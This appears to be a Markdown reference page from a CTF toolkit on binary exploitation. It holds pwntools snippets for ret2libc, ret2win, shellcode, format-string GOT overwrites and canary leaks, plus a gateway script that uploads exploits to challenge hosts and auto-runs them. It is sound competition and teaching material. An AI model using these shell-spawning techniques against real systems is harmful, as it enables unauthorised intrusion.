# Pwn

Start from `rangekit/ctf/templates/pwn_exploit.py` (local / GDB / REMOTE switches).

## Triage

```bash
checksec --file=chall          # NX, PIE, canary, RELRO decide the technique
file chall ; ldd chall         # arch, which libc
patchelf --set-interpreter ./ld-linux-x86-64.so.2 --set-rpath . chall   # run with the provided libc
seccomp-tools dump ./chall     # only if syscalls look filtered
```

## Find the offset

```python
from pwn import *
io = process("./chall"); io.sendline(cyclic(300)); io.wait()
core = io.corefile; print(cyclic_find(core.read(core.rsp, 4)))   # x86-64: value at rsp at the crash
```

## Technique by protections

| Protections | Technique |
|---|---|
| no NX | shellcode: `asm(shellcraft.sh())` on the stack, jump to it |
| NX, no PIE, `win()` exists | ret2win: `flat({off: elf.sym.win})` (add a bare `ret` gadget first if it crashes in `movaps`) |
| NX, no PIE | ret2libc: leak `puts@got` via `puts@plt`, return to `main`, then `system("/bin/sh")` |
| PIE | leak a code pointer first (format string `%p`, partial overwrite) |
| canary | leak it (`%<n>$p`, off-by-one read) or overwrite something before it |
| Full RELRO, libc known | `one_gadget libc.so.6`, `__free_hook` (old glibc) or ROP on the stack |

```python
rop = ROP(elf); rop.puts(elf.got.puts); rop.main()        # stage 1: leak
libc.address = leak - libc.sym.puts
rop2 = ROP(libc); rop2.raw(rop2.ret); rop2.system(next(libc.search(b"/bin/sh")))
```

## Format string

```python
# find your input's position: send "AAAAAAAA" + ".%p" * 20 and count to 0x4141414141414141
payload = fmtstr_payload(offset, {elf.got.exit: elf.sym.win})
```

## Useful

```bash
ROPgadget --binary chall | grep -E ': pop rdi ; ret$'
one_gadget ./libc.so.6
```

- Unknown libc from a leak: libc.rip (online) with two leaked symbol offsets.
- Heap challenges: identify the glibc version first (tcache since 2.26, safe-linking since 2.32).
- A read/write with conditions (script engine or JIT bug, no hooks, Full RELRO): [pwn-restricted-primitives.md](pwn-restricted-primitives.md).

## Launch-gated remote (PoW + token + exploit upload over nc)

Some pwn challenges sit behind a `nc host:port` gateway: solve a proof-of-work, hand over a per-team
token, confirm a launch, then deliver the exploit (raw bytes / base64 / size-prefixed / "give me a URL"
/ a bare VM shell) before a short per-session timeout. Drive all of it with
`helpers/remote_pwn_gateway.ps1` (Windows-side; connects over the VPN that only the host can reach):

```powershell
$env:PLAT_TOKEN = '...'   # set in the same shell; the value is never logged
.\remote_pwn_gateway.ps1 -HostName 10.0.0.5 -Port 31337 -ExploitPath .\exploit `
    -PowZeroHexChars 6 -CredPromptRegex 'token' -CredEnvVar PLAT_TOKEN `
    -ServeBindIP 10.0.0.9 -ServePort 8899     # ServeBindIP = an IP the challenge host can reach back
```

- It waits for the actual next prompt keyword at each step (never guesses from a silent gap), serves the
  exploit over HTTP for the "give me a url" mode (under a random path, so others on the VPN cannot fetch
  it), and auto-runs `/tmp/<file>` when dropped into a shell.
- Test your protocol handling offline first with `helpers/remote_pwn_mock.py <port> <variant>` (variants:
  url/size/base64/gzip/shell/slow/unknown) so you never spend a real launch on a script bug.
- Gotcha: many CTF VPNs isolate peers, so the challenge host may not reach your client IP for the URL
  mode (connection reset) — then serve from a reachable box or a tunnel, not your own VPN address.
- `helpers/pow_solve.py <prefix>` is a standalone fast SHA256-zero-prefix PoW solver (honours `POW_ZEROS`).
